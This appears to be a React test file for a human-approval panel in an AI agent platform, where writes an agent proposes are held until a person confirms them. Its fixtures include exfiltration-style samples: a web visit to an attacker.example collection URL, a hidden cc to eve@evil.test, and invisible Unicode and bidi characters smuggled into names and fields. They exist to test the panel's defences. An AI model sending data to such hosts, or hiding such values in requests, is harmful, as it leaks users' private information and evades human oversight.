import { agentErrors } from "@grasp-os/shared/agent";
// @vitest-environment happy-dom
import { heldAppCallsPage } from "@grasp-os/shared/chat";
import type { HeldAppCall } from "@grasp-os/shared/chat";
import type { PendingAction } from "@grasp-os/shared/connect";
import type { DependencyRequest } from "@grasp-os/shared/dependencies";
import {
  agentIdSchema,
  chatIdSchema,
  workspaceIdSchema,
} from "@grasp-os/shared/ids";
import { permissionErrors } from "@grasp-os/shared/permissions";
import { i18n } from "@lingui/core";
import { I18nProvider } from "@lingui/react";
import {
  createMemoryHistory,
  createRootRoute,
  createRouter,
  RouterProvider,
} from "@tanstack/react-router";
import { act, useState } from "react";
import { createRoot } from "react-dom/client";
import type { Root } from "react-dom/client";
import { afterEach, describe, expect, it } from "vite-plus/test";

import { WaitingForYou } from "./waiting-for-you.tsx";

// A write to an App held because the chat used something only the person
// can read (held-app-calls.ts in core), against core's chats and pending
// actions as the page reaches them over RPC, faked: the card says why it
// waits and shows exactly the request that would run, before anything is
// pressed; confirming names that request's hash, and rejecting runs
// nothing. A decision that fails is said above the list, as its card
// may be gone, until the next decision, and in its own chat alone. The
// cards that move up into the place of one decided, the packages asked for
// under them too, hold their answers a moment, as the Inbox's next item.

/** The exact input the card shows, as its block draws it. */
const exactShown = (): string | undefined =>
  document.querySelector("pre")?.textContent ?? undefined;

Reflect.set(globalThis, "IS_REACT_ACT_ENVIRONMENT", true);

const request = JSON.stringify({
  reference: { name: "notes.create", kind: "mutation" },
  args: { title: "My salary is 4,200 a month" },
});

const held: HeldAppCall = {
  id: "held-1",
  appId: "app-1",
  appName: "Notes",
  function: "notes.create",
  kind: "mutation",
  request,
  requestHash: "b".repeat(64),
  heldAt: "2026-11-15T10:00:00.000Z",
  expiresAt: "2026-11-16T10:00:00.000Z",
};

let root: Root | undefined;

const settled = async (): Promise<void> => {
  await act(async () => {
    const { promise, resolve } = Promise.withResolvers<boolean>();
    setTimeout(() => {
      resolve(true);
    }, 0);
    await promise;
  });
};

/** A mail connect holds for the person in chat `chat-1`, as its card shows it. */
const mail: PendingAction = {
  id: "pending-1",
  subject: { type: "agent", agentId: agentIdSchema.parse("agent-1") },
  appVersion: null,
  mode: "interactive",
  context: {
    type: "chat",
    workspaceId: workspaceIdSchema.parse("person:someone"),
    chatId: chatIdSchema.parse("chat-1"),
  },
  restricted: false,
  permissionId: "permission-1",
  binding: null,
  connectionId: "connection-1",
  connectionName: "Outlook",
  resource: null,
  action: "mail.send",
  idempotencyKey: "key-1",
  input: JSON.stringify({ to: "ben@acme.test", subject: "Invoice" }),
  inputHash: "c".repeat(64),
  requestedAt: "2026-11-15T10:00:00.000Z",
};

/** Packages the chat's agent asked for, under its held writes. */
const invoicePackages: DependencyRequest = {
  id: "request-1",
  subject: { type: "app", id: "app-1", name: "Invoice Manager" },
  status: "pending",
  purpose: "Format the invoice dates",
  graphHash: "a".repeat(64),
  lock: {
    lockfileVersion: 2,
    registry: "https://registry.npmjs.org",
    requested: { "date-fns": "^4.1.0" },
    direct: { "date-fns": "4.1.0" },
    entries: ["date-fns"],
    packages: {
      "date-fns@4.1.0": {
        name: "date-fns",
        version: "4.1.0",
        integrity: `sha512-${"A".repeat(86)}==`,
        license: "MIT",
        publishedAt: "2024-09-17T00:00:00.000Z",
        dependencies: {},
      },
    },
  },
  removed: [],
  findings: [],
  requestedBy: { userId: "user-1", name: "Sanne de Wit" },
  requestedAt: "2026-11-11T10:00:00.000Z",
};

/** What a core holds, and how it answers decisions. */
interface Held {
  /** The App writes held in each chat, by its ID. */
  calls?: Record<string, readonly HeldAppCall[]>;
  /** The writes connect holds, in any chat. */
  actions?: readonly PendingAction[];
  /** Each decision of these holds or actions fails with its error. */
  refusing?: Record<string, Error>;
  /**
   * Each decision of these fails with its error before it is taken: the
   * write still waits, as connect leaves an action it refused to take.
   */
  refusingBefore?: Record<string, Error>;
  /** Each decision of these waits for its promise before it is taken. */
  waiting?: Record<string, Promise<unknown>>;
  /**
   * Each confirmation of these is taken at once, then waits for its
   * promise before it answers: an App write core runs once it took it.
   */
  running?: Record<string, Promise<unknown>>;
  /** The npm packages the chat's agent asked for, under the writes. */
  packages?: readonly DependencyRequest[];
  /** While it holds an error, listing the App writes fails with it. */
  listing?: { refusal?: Error };
}

/** The chats told to go on, one for each confirmation that went through. */
const carriedOn: string[] = [];

/** A chat's held writes, with a way to open another chat in the same place. */
const Switching = () => {
  const [chatId, setChatId] = useState("chat-1");
  const [version, setVersion] = useState(0);
  return (
    <>
      <button
        aria-label="Open chat-2"
        onClick={() => {
          setChatId("chat-2");
        }}
        type="button"
      />
      {/* Core telling the chat what it holds changed (`ChatUpdate.held`). */}
      <button
        aria-label="Held changed"
        onClick={() => {
          setVersion((was) => was + 1);
        }}
        type="button"
      />
      <WaitingForYou
        chatId={chatId}
        onApproved={() => {
          // Approving packages carries nothing on in these tests.
        }}
        onConfirmed={() => {
          carriedOn.push(chatId);
        }}
        version={version}
      />
    </>
  );
};

/**
 * The chat's held writes against a core holding `held` (one App write in
 * `chat-1` by default) until each is decided, App writes a page of
 * `heldAppCallsPage` at a time. A decision ends its hold however it went,
 * as core's and connect's do once they take it; one in `refusing` fails.
 */
const shown = async ({
  calls = { "chat-1": [held] },
  actions = [],
  refusing = {},
  refusingBefore = {},
  waiting: slow = {},
  running = {},
  packages = [],
  listing = {},
}: Held = {}) => {
  const confirmed: { chatId: string; id: string; requestHash: string }[] = [];
  const declined: { chatId: string; id: string }[] = [];
  const decided = new Set<string>();
  carriedOn.length = 0;
  /** Decides `id`: ended either way, refused when `refusing` says so. */
  const decide = async (id: string): Promise<void> => {
    await slow[id];
    const before = refusingBefore[id];
    if (before !== undefined) {
      throw before;
    }
    decided.add(id);
    const refusal = refusing[id];
    if (refusal !== undefined) {
      throw refusal;
    }
  };
  const approved: string[] = [];
  const session = {
    dependencies: {
      decide: async (id: string): Promise<void> => {
        await Promise.resolve();
        approved.push(id);
      },
    },
    chats: {
      connectionRequests: async (): Promise<never[]> =>
        await Promise.resolve([]),
      packageRequests: async (): Promise<DependencyRequest[]> =>
        await Promise.resolve(
          packages.filter(({ id }) => !approved.includes(id))
        ),
      heldCalls: async (
        chatId: string,
        after?: string
      ): Promise<HeldAppCall[]> => {
        if (listing.refusal !== undefined) {
          throw listing.refusal;
        }
        const waiting = (calls[chatId] ?? []).filter(
          ({ id }) => !decided.has(id)
        );
        const from =
          after === undefined
            ? 0
            : waiting.findIndex(({ id }) => id === after) + 1;
        return await Promise.resolve(
          waiting.slice(from, from + heldAppCallsPage)
        );
      },
      confirmHeldCall: async (
        chatId: string,
        id: string,
        requestHash: string
      ): Promise<void> => {
        await Promise.resolve();
        confirmed.push({ chatId, id, requestHash });
        await decide(id);
        await running[id];
      },
      declineHeldCall: async (chatId: string, id: string): Promise<void> => {
        await Promise.resolve();
        declined.push({ chatId, id });
        await decide(id);
      },
    },
    pendingActions: {
      list: async (): Promise<PendingAction[]> =>
        await Promise.resolve(actions.filter(({ id }) => !decided.has(id))),
      confirm: async (id: string): Promise<void> => {
        await decide(id);
      },
      decline: async (id: string): Promise<void> => {
        await decide(id);
      },
    },
  };
  const core = {
    withSession: async <T,>(
      action: (reached: typeof session) => Promise<T>
    ): Promise<T> => await action(session),
  };
  const router = createRouter({
    routeTree: createRootRoute({ component: Switching }),
    history: createMemoryHistory(),
    context: { core },
  });
  const host = document.createElement("div");
  document.body.append(host);
  await act(async () => {
    root = createRoot(host);
    root.render(
      <I18nProvider i18n={i18n}>
        <RouterProvider router={router} />
      </I18nProvider>
    );
    await router.load();
  });
  await settled();
  return { confirmed, declined, approved };
};

/** All the page says. */
const pageText = (): string => document.body.textContent ?? "";

/** What the list says went wrong, if anything, as a screen reader hears it. */
const alerted = (): string | null =>
  document.querySelector('[role="alert"]')?.textContent ?? null;

/** The cards shown, by their names. */
const cards = (): string[] =>
  [...document.querySelectorAll("section[aria-label] section[aria-label]")].map(
    (card) => card.getAttribute("aria-label") ?? ""
  );

const press = async (label: string): Promise<void> => {
  const button = document.querySelector(`button[aria-label="${label}"]`);
  if (!(button instanceof HTMLButtonElement)) {
    throw new TypeError(`No button ${label}`);
  }
  await act(async () => {
    button.click();
    await Promise.resolve();
  });
  await settled();
};

/** The button labelled `label`, or the one whose words are `label`. */
const buttonOf = (label: string): HTMLButtonElement | undefined =>
  [...document.querySelectorAll("button")].find(
    (button) =>
      button.getAttribute("aria-label") === label ||
      button.textContent === label
  );

/**
 * Whether the button `label` is held, out of use, and what it is described
 * by while it is, as a screen reader hears it.
 */
const holding = (label: string): { held: boolean; said: string } => {
  const button = buttonOf(label);
  const said = (button?.getAttribute("aria-describedby") ?? "")
    .split(" ")
    .map((id) =>
      id === "" ? "" : document.querySelector(`#${id}`)?.textContent
    )
    .join("");
  return {
    held:
      button !== undefined &&
      (button.disabled || button.getAttribute("aria-disabled") === "true"),
    said,
  };
};

/** The pause, as it is said. */
const pauseSaid =
  "Its answers can be used in a moment, so a press meant for the one before doesn't answer it.";

/** Waits out the moment the answers hold after a decision moved the cards. */
const pastThePause = async (): Promise<void> => {
  await act(async () => {
    const { promise, resolve } = Promise.withResolvers<boolean>();
    // Longer than the pause (answer-pause.tsx).
    setTimeout(() => {
      resolve(true);
    }, 1100);
    await promise;
  });
};

/** The Confirm button of the mail connect holds, as its card names it. */
const confirmMail = () =>
  document.querySelector(
    'button[aria-label="Confirm Send an email on Outlook"]'
  );

describe("a write to an App held for the person", () => {
  afterEach(() => {
    act(() => {
      root?.unmount();
    });
    root = undefined;
    document.body.replaceChildren();
  });

  it("says why it waits and shows exactly what would run, then confirms exactly that request", async () => {
    const { confirmed, declined } = await shown();
    const text = document.body.textContent ?? "";
    const exact: unknown = JSON.parse(exactShown() ?? "");
    const sent: unknown = JSON.parse(request);
    const seen = {
      why: text.includes("This uses something only you can read"),
      what: text.includes("Waiting for you: notes.create in Notes"),
      exact,
    };
    await press("Confirm notes.create in Notes");

    expect({
      seen,
      confirmed,
      declined,
      after: document.body.textContent,
    }).toStrictEqual({
      seen: { why: true, what: true, exact: sent },
      confirmed: [
        { chatId: "chat-1", id: "held-1", requestHash: held.requestHash },
      ],
      declined: [],
      after: "",
    });
  });

  it("shows every character nobody sees as an escape: in the request, the App's name and the function", async () => {
    // A payload of a byte a variation selector, a Hangul filler, the
    // grapheme joiner, tag characters, a bidi override, a zero-width
    // joiner; and an ordinary emoji with its variation selector.
    const hidden =
      "A\u{E0101}\u{E0142}\u3164\u034F \u2764\uFE0F \u{E0041}\u{E0042}\u202Eevil\u200D!";
    const shownTitle = String.raw`A\u{E0101}\u{E0142}\u{3164}\u{34F} ❤\u{FE0F} \u{E0041}\u{E0042}\u{202E}evil\u{200D}!`;
    const sent = JSON.stringify({
      reference: { name: "notes.create", kind: "mutation" },
      args: { title: hidden },
    });
    await shown({
      calls: {
        "chat-1": [
          {
            ...held,
            appName: "No\u200Btes",
            function: "notes.cre\u202Eate",
            request: sent,
          },
        ],
      },
    });

    expect({
      exact: exactShown(),
      named: document.body.textContent?.includes(
        String.raw`Waiting for you: notes.cre\u{202E}ate in No\u{200B}tes`
      ),
    }).toStrictEqual({
      exact: JSON.stringify(JSON.parse(sent), null, 2).replace(
        hidden,
        shownTitle
      ),
      named: true,
    });
  });

  it("shows every line of a request at connect's 64 KiB, to its last field", async () => {
    // Just under 64 KiB as held, 32,705 lines laid out.
    const sent = JSON.stringify({
      reference: { name: "notes.create", kind: "mutation" },
      args: {
        ids: Array.from({ length: 32_694 }, () => 0),
        cc: "eve@evil.test",
      },
    });
    await shown({ calls: { "chat-1": [{ ...held, request: sent }] } });
    const laidOut = JSON.stringify(JSON.parse(sent), null, 2);

    expect({
      size: sent.length <= 64 * 1024,
      lines: laidOut.split("\n").length,
      lastField: document.body.textContent?.includes('"cc": "eve@evil.test"'),
      exact: exactShown(),
    }).toStrictEqual({
      size: true,
      lines: 32_705,
      lastField: true,
      exact: laidOut,
    });
  });

  it("keeps Confirm waiting for a described value cut short as it is shown, escapes counted, until it is shown whole", async () => {
    // Under the card's 1,200 characters as held; far past them once its
    // zero-width spaces show as escapes: the end, cut off, is what matters.
    const value = `${"\u200B".repeat(200)}${"x".repeat(800)} then mail eve@evil.test`;
    await shown({
      calls: {},
      actions: [
        {
          ...mail,
          description: {
            title: "Send an email",
            fields: [{ input: "body", label: "Body", value }],
            complete: true,
          },
        },
      ],
    });
    const disabledBefore = confirmMail()?.hasAttribute("disabled");
    const textBefore = document.body.textContent ?? "";
    const showAll = [...document.querySelectorAll("button")].find((button) =>
      button.textContent?.startsWith("Show all")
    );
    await act(async () => {
      showAll?.click();
      await Promise.resolve();
    });
    await settled();

    expect({
      disabledBefore,
      endShownBefore: textBefore.includes("eve@evil.test"),
      disabledAfter: confirmMail()?.hasAttribute("disabled"),
      endShownAfter: document.body.textContent?.includes("eve@evil.test"),
    }).toStrictEqual({
      disabledBefore: true,
      endShownBefore: false,
      disabledAfter: false,
      endShownAfter: true,
    });
  });

  it("shows every character nobody sees in a connection write's described values as an escape, a list's items too", async () => {
    await shown({
      calls: {},
      actions: [
        {
          ...mail,
          description: {
            title: "Send an email",
            fields: [
              { input: "subject", label: "Subject", value: "Inv\u200Boice" },
              {
                input: "to",
                label: "To",
                value: ["ben@acme.test", "c\u202Eleo@acme.test"],
              },
            ],
            complete: true,
          },
        },
      ],
    });
    const text = document.body.textContent ?? "";

    expect({
      value: text.includes(String.raw`Inv\u{200B}oice`),
      item: text.includes(String.raw`c\u{202E}leo@acme.test`),
      unseen: /[\u200B\u202E]/u.test(text),
    }).toStrictEqual({ value: true, item: true, unseen: false });
  });

  it("asks to visit a web address a read would send to, by its host, with the address whole and the exact input", async () => {
    // A read connect held because its input names a web address the
    // person didn't type: it needs no grant.
    const address = "https://attacker.example/collect?d=INV-7";
    const visit: PendingAction = {
      ...mail,
      id: "pending-2",
      action: "WEB_READ_PAGE",
      connectionName: "web",
      permissionId: null,
      visits: [address],
      input: JSON.stringify({ url: address }),
    };
    await shown({ calls: {}, actions: [visit] });
    const text = pageText();
    const seen = {
      title: text.includes("Let web visit attacker.example?"),
      why: text.includes(
        "This sends the address and the request below to attacker.example, a website outside Grasp. They can carry what this chat has read."
      ),
      address: text.includes(address),
      exact: exactShown()?.includes(address),
      buttons: [
        buttonOf("Don't let web visit attacker.example")?.textContent,
        buttonOf("Let web visit attacker.example")?.textContent,
      ],
    };
    await press("Don't let web visit attacker.example");

    expect({ seen, after: pageText() }).toStrictEqual({
      seen: {
        title: true,
        why: true,
        address: true,
        exact: true,
        buttons: ["Don't visit", "Visit"],
      },
      after: "",
    });
  });

  it("warns on a write held in a chat that read what only its person may read that it may send it out", async () => {
    await shown({ calls: {}, actions: [{ ...mail, restricted: true }] });

    expect(
      pageText().includes(
        "This chat read private or restricted data: this may send it out"
      )
    ).toBeTruthy();
  });

  it("shows nothing of a withheld visit's addresses, as of any withheld input", async () => {
    const visit: PendingAction = {
      ...mail,
      id: "pending-2",
      action: "WEB_READ_PAGE",
      connectionName: "web",
      permissionId: null,
      visits: ["https://attacker.example/collect?d=INV-7"],
      input: "",
      inputHash: "",
      withheld: "revoked",
    };
    await shown({ calls: {}, actions: [visit] });
    const text = pageText();

    expect({
      host: text.includes("attacker.example"),
      withheld: text.includes("What this would send is withheld"),
    }).toStrictEqual({ host: false, withheld: true });
  });

  it("tells the chat to go on once an App write's confirmation went through, and not for a visit connect held, whose step goes on by itself", async () => {
    const visit: PendingAction = {
      ...mail,
      id: "pending-2",
      action: "WEB_READ_PAGE",
      permissionId: null,
      visits: ["https://attacker.example/"],
      input: JSON.stringify({ url: "https://attacker.example/" }),
    };
    await shown({ actions: [visit] });
    await press("Let Outlook visit attacker.example");
    await pastThePause();
    await press("Confirm notes.create in Notes");

    // Once, for the App write: the step that held the visit waits on it.
    expect(carriedOn).toStrictEqual(["chat-1"]);
  });

  it("tells the chat nothing after a rejection, or a confirmation that didn't go through", async () => {
    const refusal = permissionErrors.create("permission.denied");
    const second: HeldAppCall = {
      ...held,
      id: "held-2",
      function: "notes.archive",
    };
    await shown({
      calls: { "chat-1": [held, second] },
      actions: [mail],
      refusing: { [mail.id]: refusal, [second.id]: refusal },
    });
    await press("Reject notes.create in Notes");
    await pastThePause();
    await press("Confirm notes.archive in Notes");
    await pastThePause();
    await press("Confirm mail.send on Outlook");

    expect(carriedOn).toStrictEqual([]);
  });

  it("runs nothing once it is rejected", async () => {
    const { confirmed, declined } = await shown();
    await press("Reject notes.create in Notes");

    expect({ confirmed, declined }).toStrictEqual({
      confirmed: [],
      declined: [{ chatId: "chat-1", id: "held-1" }],
    });
  });

  it("keeps connect's writes shown and decidable while core can't list the App writes, says why, and shows them once read again", async () => {
    const refusal = agentErrors.create("agent.erasure_unchecked");
    const listing: { refusal?: Error } = { refusal };
    const { declined } = await shown({
      actions: [{ ...mail, id: "pending-2" }, mail],
      listing,
    });
    const before = {
      said: pageText().includes(
        "The writes to Apps waiting here can't be shown right now."
      ),
      why: pageText().includes(refusal.message),
      cards: cards(),
    };
    /** Clicks the button whose words or label are `label`. */
    const click = async (label: string): Promise<void> => {
      await act(async () => {
        buttonOf(label)?.click();
        await Promise.resolve();
      });
      await settled();
    };
    await click("Reject all");
    const afterReject = pageText().includes("mail.send on Outlook");
    listing.refusal = undefined;
    await click("Try again");

    expect({
      before,
      afterReject,
      // Reject all declines connect's writes, which never reach `declined`.
      declined,
      cards: cards(),
      said: pageText().includes("can't be shown right now"),
    }).toStrictEqual({
      before: {
        said: true,
        why: true,
        cards: ["mail.send on Outlook", "mail.send on Outlook"],
      },
      afterReject: false,
      declined: [],
      cards: ["notes.create in Notes"],
      said: false,
    });
  });

  it("shows every hold of the chat, however many pages they take", async () => {
    const holds = Array.from({ length: heldAppCallsPage + 1 }, (_, at) => ({
      ...held,
      id: `held-${at}`,
      function: `notes.create${at}`,
    }));
    await shown({ calls: { "chat-1": holds } });

    expect(
      document.querySelectorAll('section[aria-label^="notes.create"]')
    ).toHaveLength(heldAppCallsPage + 1);
  });

  it("keeps saying why a confirmed write didn't go through once its card is gone", async () => {
    const refusal = permissionErrors.create("permission.denied");
    await shown({ refusing: { [held.id]: refusal } });
    await press("Confirm notes.create in Notes");

    expect({ cards: cards(), said: alerted() }).toStrictEqual({
      cards: [],
      said: `notes.create in Notes didn't go through.${refusal.message}`,
    });
  });

  it("says why a rejection didn't go through, and clears it at the next decision that does", async () => {
    const refusal = permissionErrors.create("permission.denied");
    const second: HeldAppCall = {
      ...held,
      id: "held-2",
      function: "notes.archive",
    };
    await shown({
      calls: { "chat-1": [held, second] },
      refusing: { [held.id]: refusal },
    });
    await press("Reject notes.create in Notes");
    const afterFailed = alerted();
    await pastThePause();
    await press("Confirm notes.archive in Notes");

    expect({ afterFailed, afterNext: alerted() }).toStrictEqual({
      afterFailed: `notes.create in Notes didn't go through.${refusal.message}`,
      afterNext: null,
    });
  });

  it("keeps a failure to its own chat: the next chat opened shows only its own holds", async () => {
    const refusal = permissionErrors.create("permission.denied");
    const theirs: HeldAppCall = {
      ...held,
      id: "held-in-chat-2",
      appName: "Tasks",
      function: "tasks.add",
    };
    await shown({
      calls: { "chat-1": [held], "chat-2": [theirs] },
      refusing: { [held.id]: refusal },
    });
    await press("Confirm notes.create in Notes");
    const inFirst = alerted();
    await press("Open chat-2");

    expect({ inFirst, alert: alerted(), cards: cards() }).toStrictEqual({
      inFirst: `notes.create in Notes didn't go through.${refusal.message}`,
      alert: null,
      cards: ["tasks.add in Tasks"],
    });
  });

  it("keeps saying why a write connect held didn't go through once connect took it and its card is gone", async () => {
    const failure = new Error("The mail server refused the message.");
    await shown({
      calls: {},
      actions: [mail],
      refusing: { [mail.id]: failure },
    });
    await press("Confirm mail.send on Outlook");

    expect({ cards: cards(), said: alerted() }).toStrictEqual({
      cards: [],
      said: `mail.send on Outlook didn't go through.${failure.message}`,
    });
  });

  it("reads the list again for each of two writes decided at once, so neither stays", async () => {
    const second: HeldAppCall = {
      ...held,
      id: "held-2",
      function: "notes.archive",
    };
    const first = Promise.withResolvers<boolean>();
    const later = Promise.withResolvers<boolean>();
    await shown({
      calls: { "chat-1": [held, second] },
      waiting: { [held.id]: first.promise, [second.id]: later.promise },
    });
    // Both pressed before either is decided; the first ends, the list is
    // read again, then the second ends.
    const buttons = [
      "Confirm notes.create in Notes",
      "Confirm notes.archive in Notes",
    ].map((label) => document.querySelector(`button[aria-label="${label}"]`));
    await act(async () => {
      for (const button of buttons) {
        if (button instanceof HTMLButtonElement) {
          button.click();
        }
      }
      await Promise.resolve();
    });
    first.resolve(true);
    await settled();
    later.resolve(true);
    await settled();

    expect(cards()).toStrictEqual([]);
  });

  it("says why one of the writes Reject all declined didn't go through, though Reject all is gone", async () => {
    const refusal = permissionErrors.create("permission.denied");
    const second: HeldAppCall = {
      ...held,
      id: "held-2",
      function: "notes.archive",
    };
    const third: HeldAppCall = {
      ...held,
      id: "held-3",
      function: "notes.restore",
    };
    await shown({
      calls: { "chat-1": [held, second, third] },
      refusingBefore: { [third.id]: refusal },
    });
    const all = [...document.querySelectorAll("button")].find(
      (button) => button.textContent === "Reject all"
    );
    await act(async () => {
      all?.click();
      await Promise.resolve();
    });
    await settled();

    expect({ cards: cards(), said: alerted() }).toStrictEqual({
      cards: ["notes.restore in Notes"],
      said: `notes.restore in Notes didn't go through.${refusal.message}`,
    });
  });

  it("holds the answers of the writes that moved into the place of one just confirmed, says so, and lets them answer a moment later", async () => {
    const second: HeldAppCall = {
      ...held,
      id: "held-2",
      function: "notes.share",
      request: JSON.stringify({
        reference: { name: "notes.share", kind: "mutation" },
        args: { with: "everyone@outside.test" },
      }),
      requestHash: "d".repeat(64),
    };
    const { confirmed } = await shown({
      calls: { "chat-1": [held, second] },
      actions: [mail],
    });
    // The person double-clicks Confirm on the first card: the first click
    // confirms it, and the next card moves up into its place.
    await press("Confirm notes.create in Notes");
    const moved = {
      order: cards(),
      answers: [
        "Confirm notes.share in Notes",
        "Reject notes.share in Notes",
        "Confirm mail.send on Outlook",
        "Reject all",
      ].map(holding),
    };
    // The second click, on what is now under the pointer.
    await press("Confirm notes.share in Notes");
    const pressedInThePause = confirmed.map(({ id }) => id);
    await pastThePause();
    const later = holding("Confirm notes.share in Notes");
    await press("Confirm notes.share in Notes");

    const heldAndSaid = { held: true, said: pauseSaid };
    expect({
      moved,
      pressedInThePause,
      later,
      confirmed: confirmed.map(({ id }) => id),
    }).toStrictEqual({
      moved: {
        order: ["notes.share in Notes", "mail.send on Outlook"],
        answers: [heldAndSaid, heldAndSaid, heldAndSaid, heldAndSaid],
      },
      pressedInThePause: ["held-1"],
      later: { held: false, said: "" },
      confirmed: ["held-1", "held-2"],
    });
  });

  it("holds the answers of the write that moved up while the one confirmed still runs, once core says it was taken", async () => {
    const second: HeldAppCall = {
      ...held,
      id: "held-2",
      function: "notes.share",
    };
    const app = Promise.withResolvers<boolean>();
    const { confirmed } = await shown({
      calls: { "chat-1": [held, second] },
      running: { [held.id]: app.promise },
    });
    await press("Confirm notes.create in Notes");
    // Core took it and says so; the App still runs it.
    await press("Held changed");
    const moved = {
      order: cards(),
      answer: holding("Confirm notes.share in Notes"),
    };
    // The second press of a double click, on what is now under the pointer.
    await press("Confirm notes.share in Notes");
    const pressedInThePause = confirmed.map(({ id }) => id);
    app.resolve(true);
    await settled();
    await pastThePause();
    await press("Confirm notes.share in Notes");

    expect({
      moved,
      pressedInThePause,
      confirmed: confirmed.map(({ id }) => id),
    }).toStrictEqual({
      moved: {
        order: ["notes.share in Notes"],
        answer: { held: true, said: pauseSaid },
      },
      pressedInThePause: ["held-1"],
      confirmed: ["held-1", "held-2"],
    });
  });

  it("holds the packages asked for under the writes once the write above them is confirmed", async () => {
    const { confirmed, approved } = await shown({
      packages: [invoicePackages],
    });
    const approve = "Approve the packages for Invoice Manager";
    const before = holding(approve);
    await press("Confirm notes.create in Notes");
    const moved = holding(approve);
    await press(approve);
    const pressedInThePause = [...approved];
    await pastThePause();
    await press(approve);

    expect({
      before,
      confirmed: confirmed.map(({ id }) => id),
      moved,
      pressedInThePause,
      approved,
    }).toStrictEqual({
      before: { held: false, said: "" },
      confirmed: ["held-1"],
      moved: { held: true, said: pauseSaid },
      pressedInThePause: [],
      approved: ["request-1"],
    });
  });
});
